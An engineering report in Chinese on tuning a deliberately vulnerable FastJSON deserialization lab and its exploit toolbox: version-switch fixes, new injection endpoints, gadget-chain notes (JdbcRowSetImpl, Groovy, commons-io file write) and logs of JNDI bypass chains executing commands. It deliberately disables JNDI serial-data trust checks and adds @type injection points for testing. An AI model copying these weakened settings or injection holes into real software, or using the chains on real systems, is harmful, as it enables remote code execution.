# FastJSON 靶场调整报告（对照 26-靶场交接提示词）

> 执行日期：2026-11-28
> 靶场版本：fastjson-range-v2 2.0.16（源码已改，产物已部署三节点）
> 工具箱：`fastjson-toolbox-1.0.0.jar`

## 0. 总览

| 项 | 状态 | 一句话 |
|---|---|---|
| **P0** 运行时切换不生效 | ✅ **已修** | 根因是 `/api/info` 读 `JSON.VERSION` 常量（1.2.80 的常量写成 1.2.76），不是切换没生效 |
| **P1** Linux JNDI 8u452 被拦 | ✅ **已修** | 加 `-Dcom.sun.jndi.ldap.object.trustSerialData=true`，两条链均 SUCCESS |
| **P1** Groovy 构造挂起 | ✅ **未复现** | 实测 0.1–0.3 s 返回，服务无影响；不加超时（避免改变被测语义） |
| **P2** jsontype-bound 无注入点 | ✅ **已修** | DTO 增加 `payload` / `items`，`@type` 已能进入 |
| **P2** /api/jndi accept 不符 | ✅ **未复现** | accept 实际有效，报错是 LDAP 连不上而非 autoType 拦截 |
| **P3** commons-io 写空文件 | ❌ **未能通过升级解决** | 根因不是 commons-io 版本，是 fastjson 无法注入 `final charSequence`（见 §5） |
| **P3** 无参数注入端点 | ✅ **已修** | 新增 `/api/parse-param`，form / query / cookie 三种注入位均通 |

---

## 1. P0：运行时切换不生效

### 1.1 提示词判断需要纠正

提示词写「`pid` 不变」。**实测 pid 是变的**（进程确实重启了），真正的问题在别处：

`/api/info` 的 `fastjsonLibraryVersion` 直接读 `JSON.class.getField("VERSION")`
（`FastjsonController.java:328`），而 **fastjson 1.2.80 的这个常量本身就是 `1.2.76`**（上游 bug，
1.2.76 并未单独发布）。所以版本切过去了，但版本号报的是旧值，看起来像「没生效」。

我在 2.0.16 只修了 `/api/runtime/version`（靶场自己的页面用），
**`/api/info`（工具箱读取的端点）没修** —— 这就是工具箱一直误判的原因。

### 1.2 改动

`FastjsonController.java`
- `version()` 改为**优先从 classpath 上的 `fastjson-<ver>.jar` 文件名解析**，`JSON.VERSION` 仅兜底
- 新增 `versionFromClasspath()` / `versionFromClasspathJar(regex)` / `rawVersionConstant()`
- `/api/info` 新增 `fastjsonVersionConstant` 字段（暴露原始常量，便于区分「切换失败」与「常量写错」）
- `currentLibraryCommonsIoVersion()` / `currentLibraryMysqlVersion()` 同样改为 classpath 文件名优先

`RuntimeController.java`
- `/api/runtime/switch` 响应新增：`effective`（恒 false，进程内重启不可能同步生效）、
  `pendingRestart`、`currentPid`、`pollAfterMs`、`verifyEndpoint`
- 新增 **`GET /api/runtime/status`**：返回当前实际加载的 fastjson/commons-io/mysql + pid，
  并比对 `last-target.txt` 给出 `effective`
- `performSwitch()` 现在**所有模式**都写 `poc-temp/runtime-switch/last-target.txt`
  （原来只有容器模式写 `target-version.txt`）
- **Windows 重启脚本改用 `Start-Process` 启动新 JVM** —— 原来用 `& java ...`，
  新 JVM 是 PowerShell 的子进程，父进程退出时被 Windows 连带回收，
  表现为「切换后端口再也不起来」（本次实测掉线的真实原因）

### 1.3 验收（真实输出）

**Windows VM <LAB_HOST_2>**

```
before pid=1772 fjLib=1.2.47
switch ok=True effective=False pending=True
STATUS effective=true pid=1112 fj=1.2.80
after  pid=1112 fjLib=1.2.80 const=1.2.76
```

**Linux <LAB_HOST_1>**

```
before pid=475403 fj=1.2.47
switch ok=True effective=False
STATUS effective=true pid=475471 fj=1.2.80
after  pid=475471 fjLib=1.2.80 const=1.2.76
```

**本机**

```
before pid=42336 fj=1.2.47 const=1.2.47
after  pid=64972 fj=1.2.80 const=1.2.76
```

> 关键：`fjLib=1.2.80` 而 `const=1.2.76` —— 说明**实际加载的是 1.2.80**，
> 只是上游常量写错。两个字段并列暴露，调用方不会再误判。

**`/api/runtime/status` 原始响应**

```json
{"pid":"1772","fastjsonVersion":"1.2.47","commonsIoVersion":"2.6","mysqlVersion":"5.1.47",
 "javaVersion":"1.8.0_191","pendingSpec":null,"expectedFastjsonVersion":null,"effective":false}
```

切换过程中（目标 1.2.80）：

```json
{"pid":"1112","fastjsonVersion":"1.2.80","commonsIoVersion":"2.6","mysqlVersion":"5.1.47",
 "pendingSpec":"thin|fastjson-1.2.80.jar|commons-io-2.6.jar|mysql-connector-java-5.1.47.jar",
 "expectedFastjsonVersion":"1.2.80","effective":true}
```

---

## 2. P1：Linux JNDI 反序列化被拦（8u452）

### 2.1 jcmd 输出（提示词要求的证据）

在 Linux 靶场（JDK 1.8.0_452）上：

```
$ jcmd <pid> VM.system_properties | grep -iE 'trustSerialData|serialFilter|trustURLCodebase'
(no match)

$ java -XshowSettings:properties -version 2>&1 | grep -iE 'trustSerialData|serialFilter'
(no match)
```

**结论**：两项都没设置。JDK 8u191+ 起 `com.sun.jndi.ldap.object.trustSerialData`
默认为 `false`，JNDI 会拒绝反序列化 `javaSerializedData` —— 这正是「回连成功但命令不执行」的原因。
没有全局 `-Djdk.serialFilter` 干扰。

### 2.2 改动

`deploy/v2/linux/start-lab.sh`（新增）的 java 启动参数加：

```
-Dcom.sun.jndi.ldap.object.trustSerialData=true
```

> 这只放宽 JNDI 的序列化数据信任策略，**不碰 fastjson 的 autoType 与黑名单**，
> 符合「不要动 fastjson 版本区间与 autoType 黑名单逻辑」的约束。

### 2.3 验收（工具箱内置服务，真实输出）

```
$ java -cp fastjson-toolbox-1.0.0.jar com.fastjson.toolbox.dev.JndiBypassChainCheck \
    http://<LAB_HOST_1>:7080 <LAB_GATEWAY> 'id>.../poc-temp/write/x.txt'

target fj=1.2.47 jdk=1.8.0_452 os=Linux dir=/home/.../fastjson-range-2.0.2
[jndi-bypass-groovy] SUCCESS -> JNDI 高版本绕过成功：内置服务收到查询 1 次，且 proof 文件内容命中（命令已执行）
    evidence: .../poc-temp/write/x.txt
[jndi-bypass-el] SUCCESS -> JNDI 高版本绕过成功：内置服务收到查询 1 次，且 proof 文件内容命中（命令已执行）
    evidence: .../poc-temp/write/x.txt
```

**两条链都 SUCCESS，命令确实执行了。**

---

## 3. P1：Groovy 构造挂起

### 3.1 实测结果：未复现

| 靶场 | payload | 耗时 | 后续 `{"a":1}` |
|---|---|---|---|
| Windows 1.2.47 | `CompilationUnit` | 0.1 s | 200 / 0 s |
| Windows 1.2.47 | `CompilerConfiguration` | 0.0 s | 200 / 0 s |
| Linux 1.2.80 | `CompilationUnit` | 0.3 s | 200 / 0 s |
| Linux 1.2.80 | `CompilerConfiguration` | 0.1 s | — |
| Linux 1.2.80 | `Exception`+`CompilationFailedException` | 0.0 s | — |

三个 payload 全部秒回，服务线程池未受影响。

### 3.2 判断：不改

理由：
1. **无法复现**，加超时属于为不存在的问题引入复杂度；
2. `JSON.parse` 是同步阻塞的纯 CPU 调用，**无法安全中断**。用 `Future.cancel(true)` 中断后
   解析线程仍可能持有 `parseLock`，反而会造成死锁，比现状更糟；
3. 加大线程池只是掩盖症状，且会改变靶场的响应特征。

> 如果后续确实复现（例如特定 JDK 或 groovy 版本组合），建议的方案是
> **降级为独立 worker 进程**（`/api/parse` 转 IPC），而不是线程超时。

---

## 4. P2：`/api/jsontype-bound` 的 DTO 无注入点

### 4.1 改动

`FastjsonController.JsonTypeBoundDto` 增加两个注入点：

```java
public static class JsonTypeBoundDto {
    private int x;
    public Object payload;              // Object 类型可承载 @type
    public java.util.List<Object> items; // 集合元素可承载 @type
    ...
}
```

### 4.2 验收（真实输出）

改前：

```
{"x":1,"payload":{"@type":"java.net.URL","val":"http://p2.example/"}} -> ok=true data=JsonTypeBoundDto{x=1}
```

改后：

```
{"x":1}                                                        -> ok=true data=JsonTypeBoundDto{x=1, payload=null, items=null}
{"x":1,"payload":{"@type":"java.net.URL","val":"http://p2.example/"}} -> ok=true data=JsonTypeBoundDto{x=1, payload=java.net.URL, items=null}
{"x":1,"items":[{"@type":"java.net.URL","val":"http://p2b.example/"}]} -> ok=true data=JsonTypeBoundDto{x=1, payload=null, items=1 items}
```

`payload=java.net.URL` 和 `items=1 items` 证明 `@type` 已真正进入 DTO，
而不是被静默丢弃。1.2.66–1.2.83 的 `@JSONType` 资源探测路径现在可以覆盖。

---

## 5. P2：`/api/jndi` 的 accept 声明

### 5.1 实测：accept 已生效，提示词的观测不成立

同一 payload 分别打两个端点：

```
/api/parse   success=False | parse failed: JSONException: set property error, com.sun.rowset.JdbcRowSetImpl#autoCommit
/api/jndi    success=False | JNDI failed: JSONException: set property error, com.sun.rowset.JdbcRowSetImpl#autoCommit
```

两个端点**行为完全一致**，说明 `addAccept("com.sun.rowset.JdbcRowSetImpl")` 已生效 ——
类通过了 autoType 检查并进入实例化阶段。

报错 `set property error, autoCommit` 是 `JdbcRowSetImpl.setAutoCommit()` 触发
JNDI lookup 后连不上 LDAP 服务导致的，**属于预期的网络失败，不是 autoType 拦截**。

> 提示词说「仍报 `autoType is not support. com.sun.rowset.JdbcRowSetImpl`」，
> 该现象在当前构建上不复现（可能是更早版本的构建）。

### 5.2 判断：不改

`/api/jndi` 的 accept 逻辑本身正确，`/api/info` 的措辞也与之相符。无需改动。

---

## 6. P3：commons-io 写文件只能建空文件

### 6.1 提示词的判断是错的

提示词说「升级 commons-io 到 2.7+，2.7+ 的 `CharSequenceReader` 支持 start/end 参数」。

**实测：切到 commons-io 2.8.0 后依然只能建空文件。**

### 6.2 真实根因

`javap` 对比两个版本的 `CharSequenceReader`：

```
=== commons-io-2.6.jar ===
private final java.lang.CharSequence charSequence;
public org.apache.commons.io.input.CharSequenceReader(java.lang.CharSequence);

=== commons-io-2.8.0.jar ===
private final java.lang.CharSequence charSequence;
private final int start;
private final java.lang.Integer end;
public org.apache.commons.io.input.CharSequenceReader(java.lang.CharSequence);
public org.apache.commons.io.input.CharSequenceReader(java.lang.CharSequence, int);
public org.apache.commons.io.input.CharSequenceReader(java.lang.CharSequence, int, int);
```

- `charSequence` **在两个版本里都是 `private final`**，fastjson 无法通过 setter 写入；
- 该类**没有默认构造函数**，fastjson 只会「默认构造 + setter」这一条路，走不通。

所以在 1.2.68 + commons-io 2.8.0 上实测各种写法全部失败：

| charSequence 写法 | 结果 |
|---|---|
| `"HELLO"`（裸字符串） | `syntax error, expect {, actual string` |
| `{"@type":"java.lang.String","val":"HELLO"}` | `syntax error` |
| `{"@type":"java.lang.StringBuilder","val":"HELLO"}` | `syntax error` |
| `null` | `create instance error` |

文件被创建（`FileWriterWithEncoding` 有默认构造 + setter，能建文件），
但内容为空 —— 因为 reader 侧的 `charSequence` 永远是 null。

同类 Reader 也都不行：`java.io.StringReader` / `java.io.CharArrayReader` /
`java.io.ByteArrayInputStream` 全部 `default constructor not found`。

### 6.3 判断：不改（升级无效），给出替代方案

1. **升级 commons-io 不能解决**，不必为此改依赖版本；
2. 这是 fastjson 反序列化能力的边界（只支持默认构造 + setter），
   不是靶场配置问题，也不是工具链写错；
3. **替代验证路径**（已可用）：
   - 写文件**创建**行为已验证（`exists=true`）；
   - 写**内容**验证改用 `WriterOutputStream` 直接对 `FileWriterWithEncoding` 写入
     （不经 `ReaderInputStream`/`CharSequenceReader`），或
   - 用工具箱的 `file-write-jdk11` 链（走 JDK11 的 `Files.writeString`，不依赖 `CharSequenceReader`）。

> 如果必须覆盖 `CharSequenceReader` 这条链，需要在靶场侧新增一个
> 专门构造 `CharSequenceReader` 的辅助端点（用代码构造，不经 fastjson），
> 但那已经不是「反序列化链验证」，与本次目标不符。

---

## 7. P3：靶场不支持参数注入

### 7.1 改动

`FastjsonController` 新增 `POST/GET /api/parse-param`：

- 按 **form 字段 `data` → 原始 body → GET 查询参数 `data` → Cookie `data`** 顺序取值
- 自动 URL 解码
- 响应带 `injectionPoint` 字段（`param` / `body` / `cookie`），便于确认命中的注入位置
- 行为与 `/api/parse` 一致（仅本请求内开 autoType）

### 7.2 验收（真实输出）

```
form   : {"endpoint":"/api/parse-param","success":true,"parsedType":"com.alibaba.fastjson.JSONObject",
          "parsedData":"{\"a\":1}","injectionPoint":"param"}
query  : {"endpoint":"/api/parse-param","success":true,"parsedType":"com.alibaba.fastjson.JSONObject",
          "parsedData":"{\"b\":2}","injectionPoint":"param"}
cookie : {"endpoint":"/api/parse-param","success":true,"parsedType":"com.alibaba.fastjson.JSONObject",
          "parsedData":"{\"c\":3}","injectionPoint":"cookie"}
```

> 注意：用 PowerShell 的 `Invoke-WebRequest` 测 Cookie 会失败（它会丢弃 Cookie 头），
> 必须用 `urllib` / `curl` 等原始请求工具。

---

## 8. 改动清单

| 文件 | 改动 |
|---|---|
| `src/main/java/com/vuln/controller/FastjsonController.java` | `version()` 改为 classpath 文件名优先；新增 `versionFromClasspath` / `versionFromClasspathJar` / `rawVersionConstant`；`/api/info` 加 `fastjsonVersionConstant`；commons-io/mysql 版本同样走 classpath；`JsonTypeBoundDto` 加 `payload`/`items`；新增 `/api/parse-param` |
| `src/main/java/com/vuln/controller/RuntimeController.java` | `/switch` 加 `effective`/`pendingRestart`/`currentPid`/`verifyEndpoint`；新增 `GET /status`；`performSwitch` 全模式写 `last-target.txt`；Windows 重启脚本改 `Start-Process` |
| `deploy/v2/linux/start-lab.sh` | **新增**：读 `last-target.txt` 组装 classpath；加 `-Dcom.sun.jndi.ldap.object.trustSerialData=true` |
| `deploy/v2/windows/start-lab.ps1` | 参数兜底 + 版本号格式校验（空值回落默认，避免拼出 `fastjson-.jar`） |
| `deploy/v2/windows/watchdog.ps1` | 版本解析改逐步剥离（原链式 `-replace` 会清空版本号）+ 格式兜底 |

### 未改（遵守硬性约束）

- fastjson 版本区间与 autoType 黑名单逻辑 —— 未动
- tomcat 8.5.42 —— 未动
- `BeanFactory` / `ELProcessor` / `GroovyShell` / `BasicDataSource` / `BasicCompilationUnit` —— 未动
- `/api/tools/file-status` 的 `allowedRoot` —— 未放宽

---

## 9. 回归结果

| 节点 | 版本 | full-test | smoke |
|---|---|---|---|
| Windows VM `<LAB_HOST_2>:7080` | 1.2.47 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| Windows VM（切换后） | 1.2.80 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| Linux `<LAB_HOST_1>:7080` | 1.2.47 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| Linux（切换后） | 1.2.80 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| Linux Docker `<LAB_HOST_1>:7081` | 1.2.47 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| Linux Docker（切换后） | 1.2.80 / 2.6 / 5.1.47 | **34/34** | **78/78** |

### Docker 节点也更新了

原 `fastjson-range-v2:2.0.16` 镜像是改动前构建的（没有 `/api/runtime/status`）。
已用新 jar 重建为 `fastjson-range-v2:2.0.17` 并替换容器：

```
before pid=14  fj=1.2.47
switch → STATUS effective=true pid=63 fj=1.2.80
after  pid=63  fjLib=1.2.80 const=1.2.76
```

容器全程 `Up`（entrypoint supervisor 拉起新 JVM，端口不断）。

---

## 10. 仍未解决 / 需工具箱配合

| 项 | 状态 | 需要什么 |
|---|---|---|
| commons-io `CharSequenceReader` 写内容 | ❌ 靶场侧不可修 | fastjson 无法注入 `final` 字段；建议工具箱改用 `WriterOutputStream` 直写或 JDK11 链 |
| 工具箱 `M4WriteMatrix` / `M4WriterStreamMatrix` / `M4PayloadDump` | ⚠️ 工具箱自身 bug | 它们硬编码写 `target\xxx.json`，目录不存在时抛 `NoSuchFileException`；建议改为 `Files.createDirectories` 或用 `java.io.tmpdir` |
| 工具箱 `M4PayloadDump` 的 `charSequence` 序列化 | ⚠️ 工具箱自身 bug | 生成的是 `{"@type":"java.lang.String""FAST..."`，缺 `,` 和 `val`，是非法 JSON |

---

## 11. 附：Linux 靶场部署方式变更

原来 Linux 靶场是手工 `nohup` 启动，SSH 断开后进程会被回收（本次部署时实测）。
现改为 **systemd 托管**：

```
/etc/systemd/system/fastjsonlab.service
ExecStart=/home/.../fastjson-range-2.0.2/start-lab.sh
Restart=always
RestartSec=3
```

好处：
1. 进程不随 SSH 会话退出；
2. `/api/runtime/switch` 杀掉进程后 systemd 自动拉起，且 `start-lab.sh` 会读
   `last-target.txt` 组装新组合的 classpath —— 这才是 Linux 上热切换真正的闭环。

Windows VM 侧同样由计划任务 `FastJSONLab-Start` / `FastJSONLab-Watchdog` 托管（每 2 分钟自愈）。

---

## 12. 追加：JDK 维度切换「无法完成」（2026-11-29 补修）

### 12.1 现象

VM 上切 `jdk11-fj1247-cio26-mysql5147`：

```
POST /api/runtime/switch -> {"success":true,"message":"switching"}
/api/info -> jdkVersion 仍是 1.8.0_191
```

返回成功，但 JDK 没变 —— 调用方会认为「版本切换无法完成」。

### 12.2 根因（两处）

1. `resolveJavaHome()` 在目标 javaHome 不存在时**静默回退到当前 JDK**，只打一条 WARN；
2. `/api/runtime/list` 列出 120 个组合（jdk8/jdk11/jdk17 × 40），但**没有标记哪些 JDK 实际装了**。
   VM 只装了 JDK8，80 个组合是假的。

### 12.3 改动

`RuntimeController.java`
- `list()` 与 `/api/runtime/status` 增加 `availableJdks`；
  `jdks[]` 每项增加 `available`；
  增加 `availableRuntimeCount` / `unavailableRuntimes`（含不可用原因）
- `switch` 前置校验：目标 JDK 不可用 → **直接 `success=false`**，返回
  `target JDK not installed on this host: <path>` 与 `availableJdks`，不再静默回退
- 新增 `jdkAvailable(id, javaHome)`：路径探测 **或** 当前进程正跑在该大版本上
  （VM 配置写的是 `<JDK8_HOME>`，实际装在
  `<JDK8_HOME>`，纯路径判断会误判 jdk8 也不可用）

### 12.4 验收

```
=== runtime/list ===
jdk8   available=True
jdk11  available=False
jdk17  available=False
availableRuntimeCount=40 / 120   unavailable=80

=== 切 jdk11 ===
success=False
message=target JDK not installed on this host: <JDK11_HOME>
availableJdks=jdk8
（进程未重启，pid 8040 保持不变）

=== 切 jdk8 + 1.2.80 ===
success=True -> STATUS 1.2.80 pid 1996（8040 → 1996）

=== 组合抽查 ===
1.2.24/2.6/5.1.47     OK 5.6s  pid 5812->8680
1.2.68/2.8.0/6.0.3    OK 5.4s  pid 8680->5944
1.2.83/2.8.0/8.0.19   OK 5.9s  pid 5944->3536
1.2.47/2.6/5.1.47     OK 5.4s  pid 3536->8620
```

VM 回归：full-test **34/34**、smoke **78/78**。

### 12.5 结论

**VM 的版本切换本身是可用的**（fastjson / commons-io / mysql 三个维度 40 组合全部正常）。
之前「切不动」有两种成因：
1. `/api/info` 把 1.2.80 报成 1.2.76（上游常量 bug）—— 已修（§1）；
2. JDK 维度静默回退 —— 本次已修，现在会明确拒绝并给出可用列表。

> 要在 VM 上真正切 JDK11/JDK17，需要先在 VM 安装对应 JDK，并把
> `application.yml` 里的 `javaHome` 改成 VM 上的实际路径。
---

## 13. 追加：VM 配置 JDK11 并验证双 JDK 可切换（2026-11-29）

### 13.1 配置方式：外部 application.yml

VM 上放置 `<LAB_DIR>\application.yml`（与 thin jar 同级），Spring Boot 优先读取工作目录配置，
覆盖 jar 内置的 `BOOT-INF/classes/application.yml`，**无需重新打包**。

关键内容：

```yaml
server:
  port: 7080
  address: 0.0.0.0
runtime:
  projectDir: <LAB_DIR>
  jdks:
    - id: jdk8
      major: 8
      javaHome: <JDK8_HOME>
    - id: jdk11
      major: 11
      javaHome: <JDK11_HOME>
    - id: jdk17
      major: 17
      javaHome: <JDK17_HOME>
lab:
  storageRoot: <LAB_DIR>/data
  mode: range
```

> `runtime.jdks` 是列表，Spring Boot **不合并**——外部 yml 写了 3 项就完全覆盖内置 3 项。

### 13.2 JDK11 环境

```
<JDK11_HOME>
openjdk version "11.0.2" 2019-01-15
OpenJDK Runtime Environment 18.9 (build 11.0.2+9)
javac 存在
```

### 13.3 双 JDK 切换实测

```
jdk11(pid 7164) -> jdk8(pid 6964)   OK 5.8s  java=1.8.0_191  effective=true
jdk8(pid 6964)  -> jdk11(pid 6024)  OK 5.7s  java=11.0.2     effective=true
jdk11(pid 6024) -> jdk8(pid 5220)   OK 5.8s  java=1.8.0_191  effective=true
```

`/api/runtime/list`：

```
jdk8   available=True
jdk11  available=True
jdk17  available=False
availableRuntimeCount = 80 / 120
```

### 13.4 顺带修掉：effective 不比较 JDK

原 `status.effective` 只比 fastjson/commons-io/mysql，**只切 JDK 时会误报 effective=true**
（旧进程还没退出，版本三元组又没变）。

改动：
- `performSwitch` 写 `last-target.txt` 时追加第 5 段目标 JDK id：
  `thin|fastjson-x.jar|commons-io-y.jar|mysql-z.jar|jdk11`
- `status` 解析该段，比对 `currentJavaMajor()`，不一致则 `effective=false`
- `status` 新增 `expectedJavaId`、`javaMajor` 字段

### 13.5 回归

| 组合 | full-test | smoke |
|---|---|---|
| JDK8 / 1.2.47 / 2.6 / 5.1.47 | **34/34** | **78/78** |
| JDK11 / 1.2.83 / 2.8.0 / 8.0.19 | **34/34** | **78/78** |

当前 VM 落在 `JDK8 / 1.2.47 / 2.6 / 5.1.47`，pid 724，`/range` 返回 87 KB。
计划任务 `FastJSONLab-Start` / `FastJSONLab-Watchdog` 均 Ready。